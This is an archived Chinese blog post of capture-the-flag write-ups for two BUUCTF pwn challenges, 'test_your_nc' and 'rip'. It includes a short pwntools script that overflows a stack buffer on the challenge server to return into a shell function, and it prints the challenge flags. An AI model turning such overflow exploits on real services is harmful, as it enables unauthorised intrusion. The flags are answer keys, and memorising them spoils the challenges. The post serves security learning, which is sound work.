---
title: BUUCTF-PWN
author: seandictionary
blog_name: SeanBlog
blog_url: https://seandictionary.top/
source_url: https://seandictionary.top/articles/buuctf-pwn
published_at: '2024-10-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- BUUCTF
- Pwn
- WriteUp
summary: 1.test\ your\ nc 对附件用IDA打卡发现主函数只有/bin/sh 对靶机用nc链接，ls看见flag cat flag查看flag flag{99519f45 dc8c 4311 b8ae a7a01a12b4b2}
  2.rip 他人详解 链接 https://www.cnblogs.com/refra
license: 版权归原作者所有
content_hash: sha256:128b6e164f26469fd16c4fcaa6cbf9edfe60cc4b1ffd427390dea4f367836b73
---

> **原文标题**：BUUCTF-PWN
> **作者 / 博客**：seandictionary（[SeanBlog](https://seandictionary.top/)）
> **原文链接**：<https://seandictionary.top/articles/buuctf-pwn>
> **发布日期**：2024-10-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 1.test_your_nc

- 对附件用IDA打卡发现主函数只有/bin/sh
- 对靶机用nc链接，ls看见flag
- cat flag查看flag
- flag{99519f45-dc8c-4311-b8ae-a7a01a12b4b2}

## 2.rip

- 他人详解-[链接](https://www.cnblogs.com/refrain-again/p/15001283.html)
- IDA打开附件查看主函数

![](./images/01.png)

- 注意到get对于输入没有长度限制，会存在栈溢出的可能
- 双击s，看左侧能得到长度为F+8
- 编写脚本

```bash
#!/usr/bin/env python
# coding=utf-8

from pwn import *
p = remote('node5.buuoj.cn', 28295)
buf = 'a' * (0xf + 0x8) + p64(0x401198).decode('latin-1') + p64(0x401186).decode('latin-1')
p.sendline(buf)
p.interactive()
```

- 执行完后就拿到了shell
- ls>cat flag拿到flag
- flag{51bb62cd-a4ff-469e-94b9-323c070d1049}
